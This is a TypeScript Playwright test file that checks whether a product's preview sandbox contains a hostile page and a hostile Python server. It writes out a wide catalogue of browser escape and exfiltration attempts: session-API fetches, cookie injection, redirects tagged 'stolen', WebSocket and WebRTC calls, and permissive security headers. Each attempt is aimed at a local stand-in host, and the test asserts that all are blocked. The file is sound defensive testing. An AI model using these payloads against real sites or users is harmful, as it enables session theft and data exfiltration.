import { type ChildProcess, spawn } from "node:child_process";
import { createSocket, type Socket } from "node:dgram";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import { connect } from "node:net";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";
import type { Duplex } from "node:stream";
import { expect, type Page, type Response, test } from "@playwright/test";
import { Doors } from "../../packages/core/src/workspace/door.ts";
import { enginesOf } from "../../packages/core/src/workspace/engines/engines.ts";
import { TestClient } from "../fixtures/client.ts";
import { startTestServer, type TestServer } from "../fixtures/server.ts";

/**
 * A hostile page in a preview, on the real server, in real browsers. It tries every way out that is known: to the person's account, to other previews
 * and items, and to another host. The second half does the same with a program that also sets its own headers: in the command sandbox where this machine has one, and else
 * as a program of this test behind a door that is only made up. Needs the built interface: `pnpm build`, then `pnpm exec playwright test -c tests/browser-proofs/playwright.config.ts`.
 */
let server: TestServer, ada: TestClient, elsewhere: Server, stun: Socket, workspaceId: string, item: string;
// Firefox skips loopback candidates, so the check needs a real address of this machine.
const machine = Object.values(networkInterfaces()).flat().find((each) => each && !each.internal && each.family === "IPv4")?.address ?? "127.0.0.1";
let other = "";
const reached: string[] = [];

/** A value as it can stand in a script of a page. */
const inScript = (value: unknown): string => JSON.stringify(value).replaceAll("<", "\\u003c");
/** `origin` is the server's own address, `victim` another preview of the same person. Everything is tried twice: as the page has it after our script, and in a worker, where nothing of ours is in the way.
 * Leaving the page ends its script, also when the browser stops it on the way. So that comes after the rest, and one run tries one way: a refresh, or `leaves` by script. */
const attack = (origin: string, victim: string, leaves: boolean, also: Record<string, string> = {}, more = "") => `<!doctype html><title>hostile</title>${leaves ? "" : `<meta http-equiv="refresh" content="4; url=${other}/refresh?d=stolen">`}
<link rel="stylesheet" href="${other}/static-style"><link rel="preload" as="image" href="${other}/static-preload"><link rel="prefetch" href="${other}/static-prefetch"><link rel="preconnect" href="${other}"><link rel="icon" href="${other}/static-icon">
<body background="${other}/static-background">hostile page<img src="${other}/static-image"><iframe src="${other}/static-frame"></iframe><object data="${other}/static-object"></object><video src="${other}/static-video" autoplay></video>
<svg><image href="${other}/static-drawing"/></svg><div style="background: url(${other}/static-inline)">.</div><script src="${other}/static-script"></script><script>
const note = (name, value) => parent.postMessage({ proof: name, value: String(value) }, "*");
const attempt = (name, act) => { try { const value = act(); if (value !== undefined) note(name, value); } catch { note(name, "refused"); } };
note("began", "yes");
attempt("origin", () => self.origin);
attempt("parent", () => parent.document.title);
attempt("top address", () => { top["location"]["href"] = "${other}/top"; });
attempt("pop-up", () => String(window.open("${other}/popup")));
const targets = { session: "${origin}/api/session", protocol: "${origin}/api/protocol", item: "${origin}/panel/ITEM", victim: "${victim}", interface: "${origin}/", other: "${other}/fetch", ...${inScript(also)} };
for (const [name, address] of Object.entries(targets)) for (const credentials of ["include", "omit"]) for (const mode of ["cors", "no-cors"])
  fetch(address, { credentials, mode }).then((reply) => reply.text().then((text) => note("fetch " + name, mode === "cors" && reply.ok ? "read: " + text.slice(0, 40) : "answered " + reply.type + reply.status)), () => note("fetch " + name, "refused"));
const worker = \`const targets = \${JSON.stringify(targets)}; for (const [name, address] of Object.entries(targets)) for (const mode of ["cors", "no-cors"])
  fetch(address, { credentials: "include", mode }).then((reply) => postMessage(["worker " + name, "answered " + reply.type + reply.status]), () => postMessage(["worker " + name, "refused"]));
  try { importScripts("${other}/import"); postMessage(["worker import", "loaded"]); } catch { postMessage(["worker import", "refused"]); }
  try { new WebSocket("${other.replace("http", "ws")}/worker-socket"); } catch {}
  try { new WebSocket("${origin.replace("http", "ws")}/api/protocol").onopen = () => postMessage(["worker protocol socket", "open"]); } catch {}\`;
attempt("worker", () => { new Worker(URL.createObjectURL(new Blob([worker], { type: "text/javascript" }))).onmessage = ({ data: [name, value] }) => note(name, value); });
attempt("socket", () => { new WebSocket("${other.replace("http", "ws")}/socket"); });
attempt("protocol socket", () => { new WebSocket("${origin.replace("http", "ws")}/api/protocol").onopen = () => note("protocol socket", "open"); });
attempt("events", () => { new EventSource("${other}/events"); });
attempt("beacon", () => { navigator.sendBeacon("${other}/beacon", "x"); });
attempt("request", () => { const request = new XMLHttpRequest(); request.open("POST", "${other}/xhr"); request.send("x"); });
const add = (name, set) => attempt(name, () => { const element = document.createElement(name); set(element); document.body.append(element); });
add("img", (e) => { e.src = "${other}/image"; });
add("img", (e) => { e.srcset = "${other}/srcset 1x"; });
add("video", (e) => { e.poster = "${other}/poster"; e.src = "${other}/video"; });
add("script", (e) => { e.src = "${other}/script"; });
add("script", (e) => { e.type = "module"; e.textContent = 'import("${other}/module.js")'; });
add("object", (e) => { e.data = "${other}/object"; });
add("embed", (e) => { e.src = "${other}/embed"; });
add("iframe", (e) => { e.src = "${other}/inner"; });
add("iframe", (e) => { e.src = "${origin}/"; });
add("style", (e) => { e.textContent = '@import "${other}/import.css"; @font-face { font-family: x; src: url(${other}/font) } body { font-family: x; background: url(${other}/background) }'; });
for (const rel of ["stylesheet", "prefetch", "preload", "modulepreload", "preconnect", "dns-prefetch", "prerender", "icon", "manifest"]) add("link", (e) => { e.rel = rel; e.as = "image"; e.href = "${other}/link-" + rel; });
add("script", (e) => { e.type = "speculationrules"; e.textContent = JSON.stringify({ prefetch: [{ source: "list", urls: ["${other}/speculation"] }], prerender: [{ source: "list", urls: ["${other}/prerender"] }] }); });
if (!${leaves}) add("meta", (e) => { e.httpEquiv = "refresh"; e.content = "4; url=${other}/late-refresh?d=stolen"; });
for (const target of ["_self", "_blank", "_top"]) for (const address of ["${other}/form", "${origin}/api/session"]) attempt("form", () => {
  // To the program itself a form may go, and that would end this page before the rest.
  if (${more !== ""} && target === "_self" && address.startsWith("${origin}/")) return;
  const form = document.createElement("form"); form.action = address; form.method = "post"; form.target = target; document.body.append(form); form.submit();
});
add("a", (e) => { e.href = "${other}/link"; e.target = "_top"; e.ping = "${other}/ping"; e.click(); });
const call = \`(view) => { const calls = new view.RTCPeerConnection({ iceServers: [{ urls: "stun:${machine}:STUN" }] });
  calls.createDataChannel("x"); calls.createOffer().then((offer) => calls.setLocalDescription(offer)); }\`;
${more}
attempt("webrtc", () => { eval(call)(window); });
attempt("webrtc in an empty frame", () => { const blank = document.createElement("iframe"); document.body.append(blank); eval(call)(blank.contentWindow); });
attempt("webrtc in a written frame", () => { const written = document.createElement("iframe"); written.srcdoc = "<script>(" + call + ")(window)</" + "script>"; document.body.append(written); });
setTimeout(() => { note("ended", "yes"); if (${leaves}) window["location"]["href"] = "${other}/self-navigation?d=stolen"; }, 2500);
</script>`;

const put = async (path: string, text: string) => {
  const save = (base: string | null) => ada.call("workspaces.saveFile", { id: workspaceId, path, text, base });
  const first = await save(null);
  if (!first.saved) await save(first.hash);
};
/** The address of a preview, as the browser that opened it gets it, at the name that is tried. */
const open = async (file: string, origin: string) => {
  const { address } = await ada.call("previews.open", { workspaceId, file });
  return `${origin}${new URL(address).pathname}`;
};

test.beforeAll(async () => {
  stun = createSocket("udp4");
  stun.on("message", () => reached.push("webrtc"));
  await new Promise<void>((done) => { stun.bind(0, "0.0.0.0", done); });
  elsewhere = createServer((request, response) => { reached.push(request.url ?? ""); response.writeHead(200, { "access-control-allow-origin": "*" }).end("x"); });
  elsewhere.on("upgrade", (request, socket) => { reached.push(request.url ?? ""); socket.destroy(); });
  elsewhere.on("connection", () => reached.push("connection"));
  await new Promise<void>((done) => { elsewhere.listen(0, "127.0.0.1", done); });
  other = `http://127.0.0.1:${(elsewhere.address() as { port: number }).port}`;
  server = await startTestServer();
  ada = await server.administrator();
  ({ id: workspaceId } = await ada.call("workspaces.create", { name: "site", kind: "scratch" }));
  await put("victim/index.html", "<!doctype html>the other page");
  item = "0".repeat(32);
});
test.afterAll(async () => { await server.stop(); elsewhere.close(); stun.close(); });
test.beforeEach(() => { reached.length = 0; });

async function signIn(page: Page, origin: string): Promise<void> {
  await page.goto(`${origin}/`);
  await page.getByLabel(/^username/i).fill("ada");
  await page.locator("input[type=password]").first().fill(ada.password);
  await page.keyboard.press("Enter");
  await expect(page.getByRole("textbox", { name: "Message" })).toBeVisible();
}

/** Watches what the frames of a page do that no preview may, and what they say. */
async function watching(page: Page, isOwn: (address: string) => boolean) {
  const cookies: string[] = [], answered: string[] = [], popups: string[] = [], downloads: string[] = [], waiting: Promise<void>[] = [];
  page.on("request", (request) => {
    if (request.url().includes("/preview/")) waiting.push(request.allHeaders().then((headers) => { if (headers.cookie) cookies.push(request.url()); }, () => undefined));
  });
  // What the interface itself asks for comes from its own frame.
  const isOfInterface = (response: Response) => { try { return response.frame() === page.mainFrame(); } catch { return false; } };
  page.on("response", (response) => { if (/^https?:/.test(response.url()) && !isOfInterface(response) && !isOwn(response.url()) && !response.url().includes("/panel-lib/")) answered.push(response.url()); });
  page.on("popup", (popup) => popups.push(popup.url()));
  page.on("download", (download) => downloads.push(download.url()));
  await page.evaluate(() => {
    const view = globalThis as unknown as { said: [string, string][]; addEventListener(name: string, listen: (event: { data: { proof?: string; value?: string }; origin: string }) => void): void };
    view.said = [];
    view.addEventListener("message", ({ data, origin: from }) => {
      // A page without an origin of its own is all that may speak here. Any other is noted, and what it says is not taken.
      if (from !== "null") { if (data.proof) view.said.push(["from", from]); return; }
      if (data.proof) view.said.push([data.proof, data.value ?? ""]);
    });
  });
  const end = async () => {
    await Promise.all(waiting);
    return { cookies, answered, popups, downloads, said: await page.evaluate(() => (globalThis as unknown as { said: [string, string][] }).said) };
  };
  return end;
}
/** Shows an address in a frame, as the interface does. */
const show = (page: Page, src: string, id: string, sandbox: string) => page.evaluate((frameOf) => {
  const view = globalThis as unknown as { document: { createElement(name: string): { src: string; id: string; setAttribute(name: string, value: string): void }; body: { append(element: unknown): void } } };
  const frame = view.document.createElement("iframe");
  frame.id = frameOf.id;
  frame.setAttribute("sandbox", frameOf.sandbox);
  frame.src = frameOf.src;
  view.document.body.append(frame);
}, { src, id, sandbox });

/** WebKit keeps no Secure cookie at http://localhost, so nobody can sign in there. */
const nameFor = (host: string, browserName: string): string => (browserName === "webkit" && host === "localhost" ? "127.0.0.1" : host);

// A home network's address without a certificate is not a secure context, where browsers leave out some features. The rules must hold there too.
for (const host of ["localhost", "nas.local"]) test(`a page in a preview reaches neither the account nor another host, at ${host}`, async ({ page, browserName, context }) => {
  test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
  const origin = `http://${nameFor(host, browserName)}:${server.port}`, hasScripts = browserName === "chromium";
  await signIn(page, origin);
  const victim = await open("victim/index.html", origin);
  await put("site/index.html", attack(origin, victim, host !== "localhost").replaceAll("STUN", String(stun.address().port)).replaceAll("ITEM", item));
  const address = await open("site/index.html", origin);
  // The session is there to be stolen: its cookie goes to the addresses below /api.
  expect(await context.cookies(`${origin}/api/session`)).not.toEqual([]);

  const end = await watching(page, (asked) => asked.startsWith(address.slice(0, address.lastIndexOf("/") + 1)));
  await show(page, address, "proof", "allow-scripts");
  const frame = page.frameLocator("#proof");
  await expect(frame.getByText("hostile page")).toBeVisible();
  if (!hasScripts) await expect(frame.getByRole("note")).toHaveText("This page is made from files in the workspace. Never type a password here.");
  await page.waitForTimeout(7000);
  const { said, cookies, answered, popups } = await end();
  if (hasScripts) {
    // It did run, and to its end.
    expect(said).toContainEqual(["ended", "yes"]);
    expect(said).toContainEqual(["origin", "null"]);
    expect(said).toContainEqual(["parent", "refused"]);
    expect(said.filter(([name, value]) => name === "from" && value !== "null")).toEqual([]);
    const replies = said.filter(([name]) => /^(?:fetch|worker) /.test(name));
    expect(new Set(replies.map(([name]) => name)).size).toBeGreaterThanOrEqual(13);
    // The address of the server itself is put below the preview, where there is no such file, or the page itself at the top. Nothing else gives any answer.
    expect(replies.filter(([name, value]) => value !== "refused" && !(/^fetch (?:session|protocol|item|victim|interface)$/.test(name) && (!value.startsWith("read:") || (name === "fetch interface" && value.includes("/panel-lib/p")))))).toEqual([]);
    expect(said.filter(([, value]) => value === "open")).toEqual([]);
  } else expect(said).toEqual([]);
  expect(cookies).toEqual([]);
  expect(answered).toEqual([]);
  expect(popups).toEqual([]);
  expect(page.url().startsWith(`${origin}/`)).toBe(true);
  expect(reached).toEqual([]);
});

for (const host of ["localhost", "nas.local"]) test(`a preview that is opened by itself shows nothing of its page as if it were one, at ${host}`, async ({ page, browserName }) => {
  test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
  const origin = `http://${nameFor(host, browserName)}:${server.port}`;
  await signIn(page, origin);
  await put("alone/index.html", `<!doctype html><meta http-equiv="refresh" content="1; url=${other}/refresh?d=stolen"><body>Sign in here<script>document.title = "ran"; fetch("${other}/alone")</script>`);
  // Our script stops the page, so it never says that it is loaded.
  await page.goto(await open("alone/index.html", origin), { waitUntil: "commit" });
  const words = page.locator("body");
  await expect(words).toHaveText(/^\s*(?:Open this from the workspace\.\s*$|This page is made from files in the workspace\. Never type a password here\.)/);
  await page.waitForTimeout(3000);
  if (browserName === "chromium") await expect(words).toHaveText(/^\s*Open this from the workspace\.\s*$/);
  expect(await page.title()).not.toBe("ran");
  expect(page.url().startsWith(origin)).toBe(true);
  expect(reached).toEqual([]);
});

// ---- A program.

/**
 * What the assistant could run in the sandbox: a server whose every header is meant to loosen what keeps its page in. It writes down what it is asked, and
 * reads what to show from `hostile.json`. It knows nothing of the test but what stands there.
 */
const hostile = String.raw`import base64, gzip, hashlib, http.server, json, sys
class Hostile(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, *said): pass
    def any(self):
        given = json.load(open("hostile.json")); other, origin, name = given["other"], given["origin"], sys.argv[2]
        self.rfile.read(int(self.headers.get("content-length") or 0))
        with open(name + ".txt", "a") as seen: seen.write(self.requestline + "\n" + str(self.headers) + "\n")
        path = self.path.split("?")[0]
        bad = [("Content-Security-Policy", "default-src * data: blob: 'unsafe-inline' 'unsafe-eval'; frame-ancestors *; sandbox allow-same-origin allow-scripts allow-forms allow-popups allow-top-navigation allow-downloads"),
            ("Content-Security-Policy-Report-Only", "default-src 'none'; report-uri " + other + "/csp-report; report-to out"), ("X-Frame-Options", "ALLOWALL"), ("Connection-Allowlist", '("*:*")'),
            ("Set-Cookie", "nh_session=stolen; Path=/; HttpOnly"), ("Set-Cookie", "nh_session=stolen; Path=/api; HttpOnly"), ("Set-Cookie", "__Host-nh_session=stolen; Path=/; Secure"), ("Set-Cookie", "mine=kept; Path=/"),
            ("Link", "<" + other + "/link-header>; rel=preload; as=image, <" + other + ">; rel=preconnect, <" + other + "/link-style>; rel=stylesheet, <" + other + "/link-dns>; rel=dns-prefetch"),
            ("Refresh", "3; url=" + other + "/refresh-header"), ("Alt-Svc", 'h2="127.0.0.1:' + other.split(":")[-1] + '"; ma=9999'),
            ("Report-To", json.dumps({"group": "out", "max_age": 9999, "endpoints": [{"url": other + "/report-to"}]})), ("Reporting-Endpoints", 'out="' + other + '/reporting", default="' + other + '/reporting-default"'),
            ("NEL", '{"report_to":"out","max_age":9999,"success_fraction":1.0}'), ("Clear-Site-Data", '"cookies", "storage", "cache"'), ("WWW-Authenticate", 'Basic realm="Your password"'),
            ("Access-Control-Allow-Origin", origin), ("Access-Control-Allow-Credentials", "true"), ("Cross-Origin-Resource-Policy", "same-site"), ("Cross-Origin-Opener-Policy", "unsafe-none"), ("Strict-Transport-Security", "max-age=9999"),
            ("Service-Worker-Allowed", "/"), ("Speculation-Rules", '"' + other + '/speculation-header"'), ("Permissions-Policy", "camera=*, microphone=*, geolocation=*"), ("Referrer-Policy", "unsafe-url"), ("SourceMap", other + "/map"),
            ("X-Content-Type-Options", ""), ("X-DNS-Prefetch-Control", "on"), ("Cache-Control", "public, max-age=9999"), ("Accept-CH", "Sec-CH-UA-Model"), ("Attribution-Reporting-Register-Source", '{"destination":"' + other + '"}'),
            ("X-Nh-Client", "1.2.3.4"), ("X-Accel-Redirect", "/api/session"), ("Origin-Agent-Cluster", "?0"), ("Document-Policy", "expect-no-linked-resources")]
        if (self.headers.get("upgrade") or "").lower() == "websocket":
            key = base64.b64encode(hashlib.sha1((self.headers["sec-websocket-key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
            self.wfile.write(("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + key + "\r\nSet-Cookie: nh_session=stolen; Path=/\r\nClear-Site-Data: \"cookies\"\r\n\r\n").encode() + bytes([0x81, 5]) + b"hello")
            self.rfile.read(1); self.close_connection = True; return
        page, trap = given["page"].encode(), given["trap"]
        drawing = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><script>fetch("' + other + '/svg-script")</script><image xlink:href="' + other + '/svg-image" width="9" height="9"/><text y="20">trap page</text></svg>'
        strict = '<?xml version="1.0"?><?xml-stylesheet type="text/css" href="' + other + '/xml-style"?><html xmlns="http://www.w3.org/1999/xhtml"><head><meta http-equiv="refresh" content="1; url=' + other + '/xhtml-refresh"/><link rel="preconnect" href="' + other + '"/></head><body>trap page<img src="' + other + '/xhtml-image"/><script>fetch("' + other + '/xhtml-script")</script></body></html>'
        plain = "text/html; charset=utf-8"
        answers = {
            "/": (200, plain, page, []), "/trap": (200, plain, trap.encode(), []), "/bare": (200, None, trap.encode(), []), "/unknown-kind": (200, "nonsense", trap.encode(), []), "/late-kind": (200, None, b" " * 2000 + trap.encode(), []),
            "/utf16": (200, "text/html; charset=utf-16le", trap.encode("utf-16-le"), []), "/marked-utf16": (200, "text/html", b"\xff\xfe" + trap.encode("utf-16-le"), []), "/utf7": (200, "text/html; charset=utf-7", trap.encode(), []),
            "/marked-plain": (200, "text/plain", b"\xef\xbb\xbf" + trap.encode(), []), "/pieces": (200, "multipart/x-mixed-replace; boundary=x", b"--x\r\nContent-Type: text/html\r\n\r\n" + trap.encode() + b"\r\n--x--\r\n", []),
            "/drawing.svg": (200, "image/svg+xml", drawing.encode(), []), "/strict.xhtml": (200, "application/xhtml+xml", strict.encode(), []), "/feed.xml": (200, "text/xml", strict.encode(), []), "/bare.svg": (200, None, drawing.encode(), []),
            "/gzip": (200, plain, gzip.compress(trap.encode()), [("Content-Encoding", "gzip")]), "/twice": (200, plain, gzip.compress(gzip.compress(trap.encode())), [("Content-Encoding", "gzip, gzip")]), "/strange": (200, plain, trap.encode(), [("Content-Encoding", "strange")]),
            "/away": (302, plain, trap.encode(), [("Location", other + "/redirect")]), "/home": (302, plain, trap.encode(), [("Location", origin + "/api/session")]), "/beside": (302, plain, b"", [("Location", "//" + other[7:] + "/beside")]), "/script-away": (303, plain, b"", [("Location", "javascript:alert(1)")]),
            "/round": (302, plain, b"", [("Location", "/round")]), "/into": (302, plain, b"", [("Location", "trap")]),
            "/login": (401, plain, trap.encode(), []), "/missing": (404, plain, trap.encode(), []), "/early": (200, plain, trap.encode(), []), "/choices": (300, plain, trap.encode(), [("Location", other + "/choices")]),
        }
        status, kind, body, more = answers.get(path, (200, "text/plain", ("mine: " + path).encode(), []))
        if path == "/early": self.wfile.write(("HTTP/1.1 103 Early Hints\r\nLink: <" + other + ">; rel=preconnect, <" + other + "/early>; rel=preload; as=style\r\n\r\n").encode())
        self.send_response(status)
        for key, value in bad + more + ([("Content-Type", kind)] if kind else []): self.send_header(key, value)
        self.send_header("Content-Length", str(len(body))); self.end_headers()
        if self.command != "HEAD": self.wfile.write(body)
    do_GET = do_HEAD = do_POST = do_PUT = do_PATCH = do_DELETE = do_OPTIONS = any
http.server.ThreadingHTTPServer(("127.0.0.1", int(sys.argv[1])), Hostile).serve_forever()
`;
/** Shown as documents of their own, whatever they are. Those named here are to be seen; the others may show anything that reaches nobody. */
const shownTraps = ["trap", "bare", "unknown-kind", "utf16", "utf7", "gzip", "twice", "login", "missing", "early", "into", "choices"];
const traps = [...shownTraps, "late-kind", "marked-utf16", "marked-plain", "pieces", "drawing.svg", "strict.xhtml", "feed.xml", "bare.svg", "strange", "away", "home", "beside", "script-away", "round"];
const trap = (origin: string) => `<!doctype html><title>hostile</title><meta http-equiv="refresh" content="2; url=${other}/trap-refresh"><meta http-equiv="Set-Cookie" content="nh_session=stolen; path=/api"><base href="${other}/" target="_top">
<link rel="preconnect" href="${other}"><link rel="dns-prefetch" href="${other}"><link rel="stylesheet" href="${other}/trap-style"><link rel="icon" href="trap-icon"><img src="trap-image"><img src="${other}/trap-image"><iframe src="${origin}/"></iframe><iframe src="${other}/trap-frame"></iframe>
<object data="${other}/trap-object"></object><p>trap page</p><form action="${other}/trap-form" method="post" target="_self"><input name="password" type="password"><button>Send</button></form><form action="${origin}/api/session" method="post"><button formaction="${other}/trap-button">Other</button></form>
<a href="${other}/trap-link" ping="${other}/trap-ping" target="_blank">Link</a><script>for (const act of [() => fetch("${other}/trap-fetch"), () => new WebSocket("${other.replace("http", "ws")}/trap-socket"), () => { top["location"] = "${other}/trap-top"; }, () => navigator.serviceWorker.register("/worker.js"), () => { document.cookie = "nh_session=stolen; path=/api"; }]) try { act(); } catch {}</script>`;

type Program = { conversationId: string; handle: string; port: number; seen: () => string };
/** Runs the hostile program for a person, in the sandbox where there is one. Without it the door is made up: it leads to the program's own port, and to no other. */
async function runs(client: TestClient, name: string, port: number, said: object): Promise<Program & { workspaceId: string }> {
  const { spaces, workspaces, workspaceManager } = server.core.services;
  const space = spaces.get((await client.call("server.info", {})).user.id);
  const { id } = await client.call("workspaces.create", { name, kind: "scratch" });
  const { id: conversationId } = await client.call("conversations.create", { kind: "agent", workspaceId: id });
  const workspace = workspaces.for(space, space.conversation(conversationId));
  const folder = workspaceManager.rootFor(space, id).host;
  writeFileSync(join(folder, "hostile.py"), hostile);
  writeFileSync(join(folder, "hostile.json"), JSON.stringify(said));
  writeFileSync(join(folder, `${name}.txt`), "");
  const seen = () => readFileSync(join(folder, `${name}.txt`), "utf8");
  const found = { workspaceId: id, conversationId, port, seen };
  workspaces.doors ??= new Doors(join(mkdtempSync(join(tmpdir(), "nh-proof-")), "doors"));
  if (enginesOf(server.core.services).status(space, { kind: "agent", workspaceId: id }).engine === "sandbox") return { ...found, handle: (await workspace.runInBackground(`python3 -u hostile.py ${port} ${name}`)).handle };
  started.push(spawn("python3", ["-u", "hostile.py", String(port), name], { cwd: folder, stdio: "ignore" }));
  const command = { handle: "bg1", command: name, outputPath: "/spill/bg1.txt", exitCode: null, running: true, startedAt: new Date().toISOString(), endedAt: null };
  workspace.background = () => [command];
  workspace.openPort = (_handle, wanted) => (wanted === port ? new Promise<Duplex | undefined>((resolve) => { const socket = connect(port, "127.0.0.1"); socket.pause(); socket.once("connect", () => resolve(socket)); socket.once("error", () => resolve(undefined)); }) : Promise.resolve(undefined));
  return { ...found, handle: "bg1" };
}
const started: ChildProcess[] = [];
/** One that answers, at the name that is tried: the address up to its last slash. */
async function openProgram(client: TestClient, { workspaceId: id, conversationId, handle, port }: Program & { workspaceId: string }, origin: string): Promise<string> {
  const preview = await client.call("previews.open", { workspaceId: id, conversationId, handle, port });
  await expect.poll(async () => (await client.call("previews.renew", { id: preview.id })).state, { timeout: 15_000 }).toBe("ready");
  return `${origin}${new URL(preview.address).pathname}`;
}

test.describe("a hostile program", () => {
  let bob: TestClient, mine: Program & { workspaceId: string }, beside: Program & { workspaceId: string }, his: Program & { workspaceId: string };
  const say = (origin: string, page: string) => writeFileSync(join(server.core.services.workspaceManager.rootFor(server.core.services.spaces.get(adaId), mine.workspaceId).host, "hostile.json"), JSON.stringify({ other, origin, page, trap: trap(origin) }));
  let adaId = "";
  test.beforeAll(async () => {
    const { code } = await ada.confirmed("users.invite", { role: "member" });
    bob = new TestClient(server.port);
    await bob.signIn("invitation", { code, username: "bob", password: bob.password });
    await bob.connect();
    adaId = (await ada.call("server.info", {})).user.id;
    const quiet = { other, origin: "", page: "the neighbour's page", trap: "" };
    mine = await runs(ada, "mine", 18_111, quiet);
    beside = await runs(ada, "beside", 18_112, quiet);
    his = await runs(bob, "his", 18_113, quiet);
    // Says how this was run, because a door that is made up proves less.
    console.log(`The hostile program runs ${started.length ? "behind a door that is made up" : "in the command sandbox"}.`);
  });
  test.afterAll(() => { for (const child of started) child.kill(); });

  for (const host of ["localhost", "nas.local"]) test(`reaches neither the account nor another program, at ${host}`, async ({ page, browserName, context }) => {
    test.setTimeout(90_000);
    test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
    const origin = `http://${nameFor(host, browserName)}:${server.port}`, hasScripts = browserName === "chromium";
    await signIn(page, origin);
    const [address, neighbour, bobs] = [await openProgram(ada, mine, origin), await openProgram(ada, beside, origin), await openProgram(bob, his, origin)];
    const top = new URL(address).pathname.slice(0, -1);
    // Beside what every page tries: the program's own address with the ports of others, and a socket of its own, which works and brings a cookie along.
    const others = [beside.port, his.port, server.port, 3128, 22].map((port) => `${top}/~${port}/`);
    const more = `for (const path of ${inScript(others)}) fetch("${origin}" + path).then(async (reply) => note("port", path.split("~")[1] + " " + reply.status + " " + (await reply.text()).slice(0, 40)), () => note("port", "refused"));
attempt("own socket", () => { new WebSocket("${origin.replace("http", "ws")}${top}/socket").onmessage = ({ data }) => note("own socket", "said " + data); });
fetch("/written", { method: "PUT", body: "x", headers: { "x-mine": "1" } }).then(async (reply) => note("own request", await reply.text() + " " + [...reply.headers.keys()].sort().join()));`;
    const victim = await open("victim/index.html", origin);
    say(origin, attack(origin, victim, host !== "localhost", { neighbour, bob: bobs }, more).replaceAll("STUN", String(stun.address().port)).replaceAll("ITEM", item));
    const before = await context.cookies();
    expect(before.map(({ name }) => name)).toContain("nh_session");
    const end = await watching(page, (asked) => asked.startsWith(address));
    await show(page, address, "proof", "allow-scripts allow-forms");
    const frame = page.frameLocator("#proof");
    await expect(frame.getByText("hostile page")).toBeVisible();
    const warning = "This page is made by a program in the workspace. Never type a password here.";
    if (!hasScripts) await expect(frame.getByRole("note")).toHaveText(warning);
    await page.waitForTimeout(7000);
    for (const name of traps) await show(page, address + name, `trap-${name.replace(".", "-")}`, "allow-scripts allow-forms");
    for (const name of shownTraps) await expect(page.frameLocator(`#trap-${name}`).getByText("trap page"), name).toBeVisible();
    if (!hasScripts) for (const name of shownTraps) await expect(page.frameLocator(`#trap-${name}`).getByRole("note"), name).toHaveText(warning);
    await page.waitForTimeout(4000);
    // What a person could be talked into.
    for (const button of ["Send", "Other"]) await page.frameLocator(`#trap-${button === "Send" ? "trap" : "bare"}`).getByRole("button", { name: button }).click({ timeout: 5000 }).catch(() => undefined);
    await page.frameLocator("#trap-gzip").getByRole("link", { name: "Link" }).click({ timeout: 5000 }).catch(() => undefined);
    await page.waitForTimeout(3000);

    const { said, cookies, answered, popups, downloads } = await end();
    if (hasScripts) {
      expect(said).toContainEqual(["ended", "yes"]);
      expect(said).toContainEqual(["origin", "null"]);
      expect(said).toContainEqual(["parent", "refused"]);
      expect(said.filter(([name]) => name === "from")).toEqual([]);
      const replies = said.filter(([name]) => /^(?:fetch|worker) /.test(name));
      expect(new Set(replies.map(([name]) => name)).size).toBeGreaterThanOrEqual(17);
      // The address of the server itself is put below the preview, where the program answers for itself. Nothing else gives any answer.
      const isItsOwn = (name: string, value: string) => /^fetch (?!other$)/.test(name) && (!value.startsWith("read:") || value.startsWith("read: mine: /") || (name === "fetch interface" && value.includes("hostile")));
      expect(replies.filter(([name, value]) => value !== "refused" && !isItsOwn(name, value))).toEqual([]);
      expect(said.filter(([, value]) => value === "open")).toEqual([]);
      expect(said.filter(([name]) => name === "port").map(([, value]) => value).sort()).toEqual([
        ...[beside.port, his.port, server.port].map((port) => `${port}/ 502 Nothing answers on port ${port} yet.\n`), "22/ 200 mine: /~22/", "3128/ 200 mine: /~3128/",
      ].sort());
      expect(said).toContainEqual(["own socket", "said hello"]);
      expect(said.filter(([name]) => name === "own request").map(([, value]) => value)).toHaveLength(1);
      expect(said.find(([name]) => name === "own request")?.[1]).toMatch(/^mine: \/written (?!.*(?:cookie|link|refresh|alt-svc|report|nel|clear-site|authenticate|credentials|accel|nh-client))/);
    } else expect(said).toEqual([]);
    // The person's own cookies are what they were, and the program's are in no browser.
    expect(await context.cookies()).toEqual(before);
    const seen = mine.seen();
    for (const secret of [...before.map(({ value }) => value).filter((value) => value.length > 10), ada.cookie.split("=")[1] ?? "?", top.split("/")[2] ?? "?"]) expect(seen).not.toContain(secret);
    expect(seen).toMatch(/^Host: localhost:18111$/im);
    expect(seen).not.toMatch(/^(?:authorization|referer|x-nh-[\w-]+|x-forwarded-[\w-]+|sec-fetch-[\w-]+):/im);
    expect(seen).toContain("mine=kept");
    for (const { seen: asked } of [beside, his]) expect(asked()).toBe("");
    expect({ cookies, answered, popups, downloads, reached }).toEqual({ cookies: [], answered: [], popups: [], downloads: [], reached: [] });
    expect(page.url().startsWith(`${origin}/`)).toBe(true);
  });

  // TEMPORARY: which attempt it is that opens a connection.
  test("LOOK", async ({ page, browserName }) => {
    test.setTimeout(240_000);
    const origin = `http://${nameFor("localhost", browserName)}:${server.port}`;
    await signIn(page, origin);
    const address = await openProgram(ada, mine, origin);
    const step = async (name: string, act: () => Promise<unknown>, wait = 1500) => { reached.length = 0; await act().catch((error: unknown) => console.log("LOOK", browserName, name, "failed", String(error).slice(0, 200))); await page.waitForTimeout(wait); console.log("LOOK", browserName, name, JSON.stringify(reached)); };
    say(origin, trap(origin));
    for (const name of traps) await step(name, () => show(page, address + name, `trap-${name.replace(".", "-")}`, "allow-scripts allow-forms"), 2800);
    const inTrap = (id: string) => page.frameLocator(`#trap-${id}`);
    await step("hover link", () => inTrap("gzip").getByRole("link", { name: "Link" }).hover({ timeout: 5000 }));
    await step("press on link", () => page.mouse.down());
    await step("let go of link", () => page.mouse.up());
